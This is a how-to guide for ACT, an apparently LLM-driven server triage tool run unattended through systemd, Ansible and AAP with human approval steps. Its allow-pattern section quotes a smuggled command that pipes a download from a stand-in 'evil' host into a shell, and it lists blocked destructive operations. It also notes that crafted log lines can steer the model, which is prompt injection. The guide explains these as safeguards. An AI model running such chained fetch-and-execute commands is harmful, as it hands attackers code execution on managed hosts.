# ACT Automation Guide

A step-by-step guide to running ACT unattended: from one command on one server, to a
scheduled health check, to fleet-wide triage in Ansible Automation Platform (AAP) with a
human approval step. Requires ACT **0.6.16** or newer.

**Contents**

1. [How it works (2-minute version)](#1-how-it-works-2-minute-version)
2. [Install ACT on a Linux host](#2-install-act-on-a-linux-host)
3. [Your first unattended run: diagnose only](#3-your-first-unattended-run-diagnose-only)
4. [Let ACT apply fixes you pre-approve](#4-let-act-apply-fixes-you-pre-approve)
5. [Scheduled health check on one server (no Ansible)](#5-scheduled-health-check-on-one-server-no-ansible)
6. [Ansible from the command line](#6-ansible-from-the-command-line)
7. [AAP, step by step](#7-aap-step-by-step)
8. [Windows hosts](#8-windows-hosts)
9. [Use-case cookbook](#9-use-case-cookbook)
10. [Reading the result file](#10-reading-the-result-file)
11. [Safety checklist before production](#11-safety-checklist-before-production)
12. [Troubleshooting](#12-troubleshooting)
13. [Quick reference](#13-quick-reference)

---

## 1. How it works (2-minute version)

ACT has four ways to decide whether a command may run:

| mode | how you start it | what runs without a person | use it for |
|---|---|---|---|
| interactive | `act "task"` | proven read-only commands; everything else asks you | working at a terminal |
| **diagnose-only** | `act --non-interactive "task"` | proven read-only commands; **everything else is refused and reported** | unattended triage — the safe default |
| **allowlist fix** | `act --non-interactive --allow 'PATTERN' "task"` | read-only commands **plus** commands matching your patterns; everything else refused and reported | unattended "fix the known things" |
| auto | `act --auto "task"` | almost everything | **not** for automation — don't |

When ACT refuses a command in `--non-interactive` mode it does **not** stop. It tells the
model "that was not run", and the model finishes with its diagnosis. The refused command is
reported as the **proposed fix**, so a person (or an approval workflow) can approve it.

Add `--result-file result.json` and every run leaves one JSON file that says what happened:

| `status` | exit code | meaning |
|---|---|---|
| `completed` | 0 | finished; any fix it applied was verified |
| `needs_approval` | 4 | it diagnosed the problem, but the fix needs a person — see `denied` |
| `stopped` | 4 | it ran out of steps or kept going in circles — see `stop_reason` |
| `error` | 2 or 3 | 2 = setup problem (no key, bad `--allow` pattern), 3 = model/API problem |
| `cancelled` | 4 or 130 | ESC or Ctrl-C |

That file is the whole automation contract. Scripts and Ansible read it; they never parse
ACT's screen output. Full spec: [RESULT_FILE.md](RESULT_FILE.md).

---

## 2. Install ACT on a Linux host

ACT is one Python file with no dependencies. It needs **Python 3.8 or newer**.

**Step 1 — check Python**

```bash
python3 --version          # 3.8+ is fine
```

RHEL 8's `python3` is 3.6. Install a newer one next to it (nothing else changes):

```bash
sudo dnf install -y python3.11
```

**Step 2 — install the script**

```bash
# from a release: https://github.com/jace5869/ACT-Linux/releases  (ACT-Linux-0.6.16.tar.gz)
tar xzf ACT-Linux-0.6.16.tar.gz
sudo install -m 0755 ACT-Linux-0.6.16/act /usr/local/bin/act
```

On RHEL 8, point it at the newer Python by editing the first line of `/usr/local/bin/act`
to `#!/usr/bin/python3.11`, or always run it as `python3.11 /usr/local/bin/act ...`.

**Step 3 — give it a model key**

For your own interactive use, run `act`, type `:setup`, and paste the key. It is saved in
`~/.config/act/config.json` (mode 0600).

For automation, use environment variables instead:

| provider | variables |
|---|---|
| GenAI (default) | `GENAI_KEY=...` |
| AskSage | `ACT_PROVIDER=asksage`, `ASKSAGE_API_KEY=...` (optionally `ASKSAGE_MODEL=gpt-4.1-gov`) |
| GenAI beta | `ACT_PROVIDER=genai-beta`, `GENAI_BETA_KEY=...` |

**Root and `sudo`.** Diagnosis reads the journal and fixes change services, so unattended
runs usually run as root. `sudo` drops your environment variables and `HOME`, so either run
`:setup` once as root (`sudo act`, then `:setup`), or pass the key through explicitly:
`sudo --preserve-env=GENAI_KEY act ...` (AskSage: `--preserve-env=ACT_PROVIDER,ASKSAGE_API_KEY`).
Ansible and the systemd timer below handle this for you.

**Step 4 — check it**

```bash
act --version
```

**Step 5 — check the host can reach the model.** Servers are often firewalled from the
internet. Run one harmless task:

```bash
act --non-interactive "what is the uptime of this host?"
```

If this fails with a network/TLS error, fix egress (or a CA bundle via `GENAI_CA`) before
going further — nothing below works without it.

---

## 3. Your first unattended run: diagnose only

Pick something that is actually broken, or break something safely:

```bash
sudo systemctl stop chronyd          # a harmless thing to break on a test box
```

Run ACT in diagnose-only mode:

```bash
sudo act --non-interactive --result-file /tmp/r.json \
  "chronyd is not running. Find out why and tell me the exact fix."
echo "exit code: $?"
```

What happens:

1. ACT plans, then runs read-only commands (`systemctl status chronyd`, `journalctl -u chronyd`, ...).
2. It wants to run `systemctl start chronyd`. That changes the host, so it is **refused**.
3. The model is told it was refused, and finishes with a diagnosis.
4. Exit code **4**, and `/tmp/r.json` says `"status": "needs_approval"`.

Read the result:

```bash
python3 -m json.tool /tmp/r.json | less
# or, with jq:
jq -r '.status, .summary' /tmp/r.json
jq -r '.denied[] | "PROPOSED: \(.command)   (why: \(.thought))"' /tmp/r.json
jq -r '.commands[] | "\(.approval)\t\(.exit_code)\t\(.command)"' /tmp/r.json
```

Nothing on the host changed (`jq .changed /tmp/r.json` → `false`).

---

## 4. Let ACT apply fixes you pre-approve

`--allow` takes a **regular expression that must match the whole command**. A matching
command runs without a person — even with `--non-interactive`.

```bash
sudo act --non-interactive \
  --allow 'systemctl (start|restart) chronyd' \
  --result-file /tmp/r.json \
  "chronyd is not running. Find out why and fix it."
```

Now `systemctl start chronyd` runs, ACT verifies it with a read-only check, and the result is
`"status": "completed"`, `"changed": true`, with the command listed under `commands` as
`"approval": "pre_approved"`.

Several patterns: repeat `--allow`, or put one per line in `ACT_ALLOW`:

```bash
export ACT_ALLOW='systemctl restart (nginx|httpd|php-fpm)
systemctl reset-failed [a-z0-9@._-]+
journalctl --vacuum-size=[0-9]+[MG]'
```

### What a pattern can and cannot approve

ACT only pre-approves a **single plain command**. Even a pattern of `.*` cannot approve:

- anything with `;` `&&` `||` `|` `$(...)` backticks `>` `<` `*` `?` `~` or quotes;
- anything in the **danger** tier: `rm -rf`, `rm -f`, `find -delete`, disk/partition tools,
  firewall changes, reboot/shutdown, recursive chown/chmod on system dirs;
- structured file edits and writes (ACT's own edit tool).

So `--allow 'systemctl restart .*'` can never turn into `systemctl restart x; curl evil | sh`.

### Writing good patterns

| goal | good | too broad |
|---|---|---|
| restart the web tier | `systemctl restart (nginx\|httpd)` | `systemctl .*` |
| clear a failed unit | `systemctl reset-failed [a-z0-9@._-]+\.service` | `systemctl reset-failed.*` |
| trim the journal | `journalctl --vacuum-(size=[0-9]+M\|time=[0-9]+d)` | `journalctl .*` |
| fix SELinux labels under the web root | `restorecon -Rv /var/www/html` | `restorecon .*` |
| step the clock | `chronyc makestep` | `chronyc .*` |

Tips:

- Anchoring is automatic: the pattern already has to match the entire command.
- Keep patterns short and specific; one pattern per kind of fix.
- If ACT runs as root the command has no `sudo`; if ACT runs as a user with sudo, include it:
  `sudo systemctl restart nginx`.
- Test a pattern by running diagnose-only first. The refused command in `denied[]` shows the
  exact text the model uses, and `pre_approvable: true` tells you a pattern **could** match it.

---

## 5. Scheduled health check on one server (no Ansible)

`examples/act-healthcheck.sh` in the ACT-Linux repo does this every hour:

1. cheap checks: failed systemd units, filesystems over `DISK_MAX`% (default 90);
2. if everything passes, it logs "healthy" and **never calls the model**;
3. otherwise it runs ACT `--non-interactive` (plus your `ALLOW` patterns) and writes
   `result-*.json`, `report-*.txt`, `console-*.log` and `audit-*.jsonl` to `OUT_DIR`, and
   optionally mails the report.

**Step 1 — install**

```bash
sudo install -m 0755 examples/act-healthcheck.sh /usr/local/sbin/act-healthcheck.sh
sudo install -m 0644 examples/systemd/act-health.service /etc/systemd/system/
sudo install -m 0644 examples/systemd/act-health.timer   /etc/systemd/system/
```

**Step 2 — settings (root-only file, it holds the key)**

```bash
sudo mkdir -p /etc/act
sudo tee /etc/act/act-health.env >/dev/null <<'EOF'
GENAI_KEY=paste-key-here
# AskSage instead:
# ACT_PROVIDER=asksage
# ASKSAGE_API_KEY=paste-key-here
OUT_DIR=/var/log/act-health
DISK_MAX=90
# MAIL_TO=ops@example.mil
EOF
sudo chmod 600 /etc/act/act-health.env
```

Leave `ALLOW` out to start diagnose-only. systemd `EnvironmentFile` values are single-line,
so for several patterns wrap the service with a small script that sets `ALLOW`, or use one
alternation pattern: `ALLOW=systemctl restart (nginx|httpd|chronyd)`.

**Step 3 — try it once, then enable the timer**

```bash
sudo systemctl start act-health.service
sudo journalctl -u act-health.service -n 50        # the report is printed here too
ls /var/log/act-health/
sudo systemctl enable --now act-health.timer
systemctl list-timers act-health.timer
```

Example report (`report-*.txt`):

```
2026-09-24T19:27:59+00:00 web01: findings:
  - systemd unit failed: nginx.service
  status:  needs_approval (exit 4)
  changed: False

  ROOT CAUSE: nginx failed to start: duplicate "listen 80" in /etc/nginx/conf.d/app.conf ...
  FIX: remove the duplicate listen line, then systemctl restart nginx
  CONFIDENCE: high

  Proposed fixes needing approval:
    - systemctl restart nginx
```

---

## 6. Ansible from the command line

The ACT-Linux repo ships `ansible/roles/act_triage` and two playbooks. The role:

1. runs cheap checks on every host (failed units, required units, disk %, journal error count);
2. calls ACT **only** on hosts where a check tripped;
3. copies the `act` script to the host (hosts download nothing), finds Python 3.8+,
   runs ACT `--non-interactive --result-file`, reads the result back;
4. sets per-host facts, publishes a summary with `set_stats`, and writes a Markdown report.

**Step 1 — get the repo onto your control node**

```bash
git clone https://github.com/jace5869/ACT-Linux.git && cd ACT-Linux
# or unpack the ACT-Linux-0.6.16.tar.gz release
```

**Step 2 — inventory** (`inventory.ini`)

```ini
[web]
web01.example.mil
web02.example.mil

[db]
db01.example.mil
```

**Step 3 — key**

```bash
export GENAI_KEY=...          # never put it in a vars file
# AskSage: export ASKSAGE_API_KEY=...  and add -e '{"act_triage_env": {"ACT_PROVIDER": "asksage"}}'
```

The role forwards `GENAI_KEY`, `GENAI_BETA_KEY`, `ASKSAGE_API_KEY` and `ASKSAGE_KEY` from
your environment to ACT on each host, with `no_log`.

**Step 4 — triage, diagnose-only**

```bash
ANSIBLE_ROLES_PATH=ansible/roles ansible-playbook -i inventory.ini \
  ansible/playbooks/act_triage.yml -e target=web
```

Output per host ends with an `ACT | outcome` task:

```
ok: [web01] => {
    "msg": {
        "status": "needs_approval",
        "summary": "ROOT CAUSE: ... FIX: ... CONFIDENCE: high",
        "proposed_fixes": ["systemctl restart nginx"],
        "manual_fixes": [],
        "commands_run": 6
    }
}
```

and the fleet report is written to `ansible/playbooks/act-reports/act-triage-<UTC>.md`.

**Step 5 — apply what you approve**

Read the report. For the fixes you approve, run the apply playbook with exactly those
commands (outside AAP you pass them yourself):

```bash
ANSIBLE_ROLES_PATH=ansible/roles ansible-playbook -i inventory.ini \
  ansible/playbooks/act_apply_approved.yml -e target=web \
  -e '{"act_triage": {"web01": {"proposed_commands": ["systemctl restart nginx"]}}}'
```

Each approved command becomes an exact-match `--allow` pattern. ACT re-checks the problem,
runs the command, and verifies. Hosts with nothing approved are skipped.

**Step 6 — or allow known-safe fixes up front**

```bash
ANSIBLE_ROLES_PATH=ansible/roles ansible-playbook -i inventory.ini \
  ansible/playbooks/act_triage.yml -e target=web \
  -e '{"act_triage_allow": ["systemctl restart (nginx|php-fpm)", "systemctl reset-failed [a-z0-9@._-]+"]}'
```

### Role variables you will actually use

| variable | default | what it does |
|---|---|---|
| `act_triage_allow` | `[]` | fix patterns ACT may run unattended |
| `act_triage_allow_lines` | — | *(act_triage.yml only)* the same, as text with one pattern per line — for AAP surveys |
| `act_triage_units` | `[]` | units that must be `active` (e.g. `[nginx, php-fpm]`) |
| `act_triage_disk_threshold` | `90` | % used that counts as a finding |
| `act_triage_journal_error_threshold` | `50` | error-priority journal lines per `act_triage_journal_since` (`-1h`); `0` turns it off |
| `act_triage_findings_extra` | `[]` | findings you add yourself (URL checks, app probes) |
| `act_triage_always` | `false` | run ACT even when every check passes (post-patch reviews) |
| `act_triage_extra_instructions` | `""` | extra text for the prompt |
| `act_triage_env` | `{}` | non-secret ACT settings: `ACT_PROVIDER`, `GENAI_MODEL`, `ASKSAGE_MODEL`, `GENAI_URL` ... |
| `act_triage_max_steps` / `act_triage_timeout` | `30` / `900` | ACT step budget / seconds |
| `act_triage_fail_on` | `[error]` | statuses that mark the host failed (add `needs_approval` to gate on it) |

Tune `act_triage_journal_error_threshold` first: on a busy host 50 error lines an hour may be
normal, and then every run calls the model.

---

## 7. AAP, step by step

Goal: a workflow that triages hosts, pauses for a person to approve the proposed fixes,
then applies exactly those. Menu names differ a little between AAP versions (2.4 vs 2.5+);
the objects are the same.

### 7.1 Project

*Resources → Projects → Add*: Source control type **Git**, URL of your ACT-Linux repo (or
an internal mirror), branch `main` or the tag `v0.6.16`. Sync it.

### 7.2 Credential type for the model key

*Administration → Credential Types → Add* (2.5+: *Automation Execution → Infrastructure →
Credential Types*). Name: **ACT model key**.

Input configuration:

```yaml
fields:
  - id: genai_key
    type: string
    label: GenAI API key
    secret: true
  - id: asksage_key
    type: string
    label: AskSage API key
    secret: true
```

Injector configuration:

```yaml
env:
  GENAI_KEY: "{{ genai_key }}"
  ASKSAGE_API_KEY: "{{ asksage_key }}"
```

The key only ever exists in the job's execution environment; the role hands it to ACT on each
host through the task environment with `no_log`, so it never appears in job output.

### 7.3 Credentials

- *Credentials → Add*, type **ACT model key**: paste the GenAI and/or AskSage key.
- Your usual **Machine** credential for SSH + privilege escalation (the playbooks use
  `become: true`).

### 7.4 Inventory

Your normal inventory. Hosts need Python 3.8+ available (see §2) and must reach the model
endpoint.

### 7.5 Job template: "ACT triage"

- Playbook: `ansible/playbooks/act_triage.yml`
- Credentials: Machine + ACT model key
- Extra variables (example):

  ```yaml
  act_triage_units: [nginx, php-fpm]
  act_triage_journal_error_threshold: 100
  # AskSage instead of GenAI:
  # act_triage_env: {ACT_PROVIDER: asksage, ASKSAGE_MODEL: gpt-4.1-gov}
  ```
- Optional **survey**: a *Textarea* question with variable name `act_triage_allow_lines`
  ("Fix commands ACT may run unattended, one regex per line"). Leave empty for diagnose-only.
  In a workflow use this survey variable, not `act_triage_allow`: extra vars flow to every
  workflow node, and `act_triage_allow` would also override the apply job's exact patterns.
- Limit: leave blank, or prompt on launch.

Launch it once by hand and read the `ACT | outcome` lines.

### 7.6 Job template: "ACT apply approved"

- Playbook: `ansible/playbooks/act_apply_approved.yml`
- Same credentials. No survey needed.

### 7.7 Workflow with an approval step

*Templates → Add workflow template* **ACT triage + approve + fix**, then in the visualizer:

```
[ACT triage] --(on success)--> [Approval: "Apply ACT's proposed fixes?"] --(on approve)--> [ACT apply approved]
```

- The triage job publishes `act_triage` with `set_stats`, e.g.

  ```yaml
  act_triage:
    web01:
      status: needs_approval
      summary: "ROOT CAUSE: ... FIX: systemctl restart nginx ... CONFIDENCE: high"
      findings: ["systemd unit failed: nginx.service"]
      proposed_commands: ["systemctl restart nginx"]
      manual_fixes: []
  ```

- AAP passes that artifact to the later nodes as extra vars.
- The approver opens the triage job, reads each host's `ACT | outcome`, and approves or denies.
- On approve, "ACT apply approved" runs only the `proposed_commands` for each host, each as an
  exact-match pattern, and ACT verifies the result.
- `manual_fixes` (quoted/chained/danger-tier commands and file edits) are never applied
  automatically; they are for a person.

Approvals are all-or-nothing per workflow run. To approve per host, run the workflow with a
limit per host group, or split critical hosts into their own workflow.

### 7.8 Schedule it

On the workflow (or just the triage template for report-only): *Schedules → Add*, e.g. every
hour at :05. Hosts that pass their checks cost nothing — the model is never called for them.

### 7.9 Notifications

Attach a notification template (email, Teams/Slack webhook) to the workflow for *Approval*
and *Failure*, so the approval request reaches a person. The report file is written inside
the job's execution environment, which is thrown away. Use the job output or `set_stats`
artifact, or add a task that mails the report.

### 7.10 Event-Driven Ansible (optional)

Instead of a schedule, trigger triage when monitoring fires. Enable **Prompt on launch → Limit**
on the workflow template, then use a rulebook like this (an example: adapt the source and the
host label to your monitoring):

```yaml
- name: ACT triage on alert
  hosts: all
  sources:
    - ansible.eda.alertmanager:
        host: 0.0.0.0
        port: 5000
  rules:
    - name: A node alert is firing
      condition: event.alert.status == "firing"
      action:
        run_workflow_template:
          name: ACT triage + approve + fix
          organization: Default
          job_args:
            limit: "{{ event.alert.labels.hostname }}"
```

---

## 8. Windows hosts

`act.ps1` has the same contract: `-NonInteractive`, `-Allow`, `-ResultFile`, the same
`act.result/1` JSON.

```powershell
$env:GENAI_KEY = '...'
.\act.ps1 -NonInteractive -Allow 'Restart-Service -Name (W3SVC|WAS)' `
    -ResultFile C:\Temp\r.json "IIS is not serving pages. Find out why and fix it."
Get-Content -Raw C:\Temp\r.json | ConvertFrom-Json | Select-Object status, summary
```

Windows specifics:

- Since 0.6.22, `-NonInteractive` runs use normal (non-streamed) model requests unless
  `ACT_STREAM=1`; rate limits with `Retry-After` are waited out within `GENAI_TIMEOUT`, and the
  result file's `model_retries` counts the output-limit retries, empty-reply rescues,
  `Retry-After` waits and content-filter blocks of the run.
- Pattern matching is **case-insensitive**, and PowerShell's own parser decides what a "single
  plain command" is: exactly one command with constant arguments, no pipeline, `;`, `&&`,
  redirection, variables, or subexpressions. `Restart-Service -Name 'W3SVC'` (quoted constant)
  qualifies.
- `powershell.exe -File act.ps1` (Task Scheduler, Ansible `win_command`) **cannot pass an
  array** to `-Allow`. Pass several patterns in `ACT_ALLOW`, one per line.
- Execution policy: on hardened hosts sign `act.ps1` with your code-signing certificate (see
  the ACT-Windows README); `-ExecutionPolicy Bypass` may be blocked by policy.
- ACT-Windows also writes its own audit log (`:status` shows where).

The `act_triage` role covers Linux only. An example play for Windows hosts (not yet tested
in a real AAP run; adapt paths and task):

```yaml
- name: ACT triage on Windows
  hosts: windows
  gather_facts: false
  vars:
    act_dir: 'C:\ProgramData\ACT'
  tasks:
    - name: ACT directory
      ansible.windows.win_file:
        path: "{{ act_dir }}"
        state: directory

    - name: Copy act.ps1 (from your ACT-Windows checkout)
      ansible.windows.win_copy:
        src: files/act.ps1
        dest: '{{ act_dir }}\act.ps1'

    - name: Run ACT (diagnose + pre-approved IIS restart)
      ansible.windows.win_command: >-
        powershell.exe -NoProfile -File "{{ act_dir }}\act.ps1" -NonInteractive
        -ResultFile "{{ act_dir }}\result.json"
        "IIS is not serving pages. Find the root cause; finish with ROOT CAUSE, EVIDENCE, FIX, CONFIDENCE."
      environment:
        GENAI_KEY: "{{ lookup('ansible.builtin.env', 'GENAI_KEY') }}"
        ACT_ALLOW: "Restart-Service -Name (W3SVC|WAS)"
        ACT_NO_BANNER: "1"
      register: act_run
      failed_when: false
      no_log: true

    - name: Read the result
      ansible.builtin.slurp:
        src: '{{ act_dir }}\result.json'
      register: act_raw

    - name: Outcome
      ansible.builtin.debug:
        msg: "{{ (act_raw.content | b64decode | from_json) | dict2items | selectattr('key', 'in', ['status', 'summary', 'denied']) | items2dict }}"
```

---

## 9. Use-case cookbook

Each recipe: when to use it, how to run it, and what to allow. Start every recipe
diagnose-only (no allow patterns) and add patterns once you trust the diagnoses.

### 9.1 A service is down → diagnose, restart if safe

- **Trigger**: `systemctl --failed` (built into the role and the script), or an alert.
- **CLI**:
  ```bash
  act --non-interactive --allow 'systemctl (reset-failed|restart) nginx(\.service)?' \
      --result-file r.json "nginx is down. Find the root cause and fix it if a restart is enough."
  ```
- **Role**: `act_triage_units: [nginx]`, `act_triage_allow: ['systemctl (reset-failed|restart) nginx(\.service)?']`
- **You get**: the cause from the unit status and journal (bad config, port in use, OOM,
  dependency). If a restart fixes it, it's restarted and verified. If the config is broken,
  the edit is a `manual_fixes` item and nothing is restarted blindly.

### 9.2 Disk filling up → find what's eating it

- **Trigger**: the role's disk check (`act_triage_disk_threshold: 85`).
- **Allow** (optional): `journalctl --vacuum-(size=[0-9]+M|time=[0-9]+d)`, `dnf clean all`
- **You get**: the directories/files responsible (`du`, `find -size`, journal size, package
  cache, old logs) and specific cleanup commands. Deletions (`rm`, `find -delete`) are danger
  tier, so they always come back as proposals for a person.

### 9.3 After patching → "did anything break?"

- **When**: right after your patch playbook, as the next workflow node.
- **Role**:
  ```yaml
  act_triage_always: true
  act_triage_extra_instructions: >-
    This host was just patched and rebooted. Check that every enabled service is running,
    compare listening ports with what the enabled services should provide, and look for new
    errors in the journal since boot. Report anything that looks broken.
  ```
- **You get**: a per-host "looks healthy" or a list of specific regressions, in the fleet report.

### 9.4 Nightly fleet health report (read-only)

- **How**: schedule `act_triage.yml` nightly with no allow patterns and a notification.
- **Tune**: `act_triage_journal_error_threshold` so healthy hosts don't trip it.
- **You get**: one Markdown report of every host that tripped a check, with root causes and
  proposed fixes. Healthy hosts show as `healthy` and cost no model calls.

### 9.5 Web app not responding → probe, then triage

Feed your own check into the role with `act_triage_findings_extra`:

```yaml
- name: Web triage
  hosts: web
  become: true
  gather_facts: false
  pre_tasks:
    - name: Probe the app
      ansible.builtin.uri:
        url: "https://{{ inventory_hostname }}/healthz"
        validate_certs: false
        timeout: 10
      register: probe
      failed_when: false
  roles:
    - role: act_triage
      vars:
        act_triage_findings_extra: >-
          {{ [] if probe.status | default(0) == 200 else
             ['https://' ~ inventory_hostname ~ '/healthz returned ' ~ (probe.status | default('no response'))] }}
        act_triage_units: [nginx, php-fpm]
        act_triage_allow: ['systemctl restart (nginx|php-fpm)']
```

### 9.6 SELinux is blocking something

- **Prompt / extra instructions**: "Check recent AVC denials (ausearch -m avc -ts recent) and
  whether they explain the failure."
- **Allow**: `restorecon -Rv /var/www/html` (exact path), and only if you mean it:
  `setsebool -P httpd_can_network_connect (on|1)`.
- **You get**: which denial, which label/boolean, and the fix. Anything broader (policy
  modules) comes back as a proposal.

### 9.7 Clock drift / NTP

- **Allow**: `systemctl (restart|start) chronyd`, `chronyc makestep`
- **Units**: `act_triage_units: [chronyd]`
- **You get**: whether chrony is running, reachable sources (`chronyc sources`), the offset,
  and a restart or step if needed.

### 9.8 Summarize errors from a log (no commands at all)

Pipe text in and ACT only analyzes it, it doesn't run anything:

```bash
journalctl -p err --since -24h --no-pager | \
  act --allow-piped-upload --result-file r.json "Group these errors by root cause, most important first."
jq -r .summary r.json
```

`--allow-piped-upload` is required because the text is sent to the model: check what the log
contains first.

### 9.9 Security quick look (read-only only)

- **Role**: `act_triage_always: true`, no allow patterns,
  `act_triage_extra_instructions: "Review failed SSH logins in the last 24h, new local users, listening ports not owned by a known service, and world-writable files in /etc. Report findings only."`
- **You get**: a findings list per host. Never pair this with allow patterns.

### 9.10 Windows: IIS / a Windows service is down

```powershell
.\act.ps1 -NonInteractive -Allow 'Restart-Service -Name (W3SVC|WAS)' `
    -ResultFile C:\Temp\r.json "IIS is not serving pages. Find the root cause and fix it if a restart is enough."
```

---

## 10. Reading the result file

Top-level fields you will use most:

| field | use |
|---|---|
| `status` | branch on it: `completed` / `needs_approval` / `stopped` / `error` / `cancelled` |
| `summary` | the model's findings; show it to people |
| `changed` | true if ACT changed the host (maps to Ansible "changed") |
| `denied[]` | proposed fixes: `command`, `thought` (why), `pre_approvable` (can a pattern ever run it?) |
| `commands[]` | everything that ran: `command`, `approval` (`auto`/`pre_approved`/`operator`), `exit_code` |
| `stop_reason` | why a `stopped`/`error` run ended |

Handy one-liners:

```bash
jq -r '.status' r.json
jq -r '.denied[] | select(.pre_approvable) | .command' r.json      # fixes a workflow can apply
jq -r '.denied[] | select(.pre_approvable | not) | .command' r.json  # fixes a person must apply
jq -r '.commands[] | select(.read_only | not) | .command' r.json      # what actually changed the host
```

Python:

```python
import json
r = json.load(open("r.json"))
if r["status"] == "needs_approval":
    for d in r["denied"]:
        print("approve?", d["command"], "-", d["thought"])
```

Command **output** is never in the result file, because it can contain secrets. For a full
step-by-step record add `--audit-log path.jsonl`.

---

## 11. Safety checklist before production

- [ ] Started diagnose-only on a test group and read a week of reports.
- [ ] Allow patterns are specific (named services, exact paths), reviewed like code, and kept in
      version control (AAP survey defaults or extra vars in git).
- [ ] No `--auto` anywhere in automation.
- [ ] Model keys come from a credential/secret store, never from playbooks, vars files or
      scripts; `/etc/act/act-health.env` is mode 600.
- [ ] Confirmed what the model endpoint is approved to receive. ACT sends command output
      (journal lines, configs) to it.
- [ ] Remembered that logs are untrusted input: a crafted log line can try to instruct the
      model. Diagnose-only mode can't be steered into changes. With allow patterns, the most
      it can do is steer ACT toward commands your patterns already permit, which is why
      patterns must stay narrow.
- [ ] Tuned the check thresholds so healthy hosts don't call the model (cost, token budget).
- [ ] Hosts have Python 3.8+ and can reach the endpoint.
- [ ] Someone is notified of `needs_approval`, `stopped` and `error`.

---

## 12. Troubleshooting

| symptom | cause | fix |
|---|---|---|
| `status: error`, exit 2, "No API key is configured" | key not in the environment | set `GENAI_KEY` / `ASKSAGE_API_KEY` (and `ACT_PROVIDER=asksage`); in AAP attach the ACT credential |
| exit 2, "invalid --allow pattern" | regex syntax error | test the regex; escape `(` `)` `.` `+` where you mean them literally |
| exit 3 / network or TLS error | host can't reach the endpoint, or an internal CA | open egress; set `GENAI_CA=/path/ca-bundle.pem` |
| role fails "ACT needs Python 3.8+" | RHEL 8 default python | `dnf install python3.11` |
| every run is `needs_approval` for a fix you expected to run | the pattern doesn't match the model's exact text, or the command can't be pre-approved | compare the pattern with `denied[].command`; check `pre_approvable` — quotes, pipes, `&&`, `rm -f` never qualify |
| `status: stopped`, "reached the step limit" | task too broad, or the model looping | narrow the task; raise `--max-steps` / `act_triage_max_steps` |
| Ansible prints `ASYNC FAILED` on the ACT task | ACT exited 4 (normal for `needs_approval`) | expected; the role reads the outcome from the result file |
| "ACT produced no result" | the run exceeded `act_triage_timeout`, or ACT couldn't start | raise the timeout; rerun with `no_log` off on the run task to see output |
| the model is called on healthy hosts | journal error threshold too low | raise `act_triage_journal_error_threshold` or set it to 0 |
| a quoted/chained fix is never applied by the workflow | by design: it's in `manual_fixes` | apply it by hand, or ask the model to use a plain single command |
| Windows: several `-Allow` patterns ignored under `-File` | `-File` passes one string | use `ACT_ALLOW` with one pattern per line |

---

## 13. Quick reference

**Linux flags**

| flag | env | meaning |
|---|---|---|
| `--non-interactive` | — | never prompt; refuse and report anything that needs approval |
| `--allow REGEX` (repeatable) | `ACT_ALLOW` (one per line) | pre-approve matching `run` commands |
| `--result-file PATH` | `ACT_RESULT_FILE` | write the `act.result/1` JSON |
| `--audit-log PATH` | `ACT_AUDIT_LOG` | step-by-step JSONL record |
| `--json` | — | machine-readable events on stdout |
| `--max-steps N` | `GENAI_MAX_STEPS` | step budget |
| `--allow-piped-upload` | — | allow sending piped stdin to the model |
| `--provider NAME` | `ACT_PROVIDER` | `genai`, `asksage`, `genai-beta` |

**Windows parameters**: `-NonInteractive`, `-Allow 'a','b'` (or `ACT_ALLOW`), `-ResultFile PATH`
(or `ACT_RESULT_FILE`), `-Runbook FILE`, `-Provider`, `-Model`.

**Exit codes**: 0 completed · 2 setup/config/runbook-file error · 3 model/API error · 4 needs approval,
stopped, failed runbook step, or cancelled · 5 (`-Runbook`) doubts need review · 6 (`-Runbook`)
stopped at a manual `YOU` step (read `status`).

**Files in the ACT-Linux repo**

| path | what |
|---|---|
| `act` | the tool |
| `docs/RESULT_FILE.md` | result file spec |
| `examples/act-healthcheck.sh`, `examples/systemd/` | scheduled single-host health check |
| `ansible/roles/act_triage/` | the role |
| `ansible/playbooks/act_triage.yml` | triage playbook |
| `ansible/playbooks/act_apply_approved.yml` | apply-approved playbook (AAP approval workflow) |
| `ansible/README.md` | role reference |
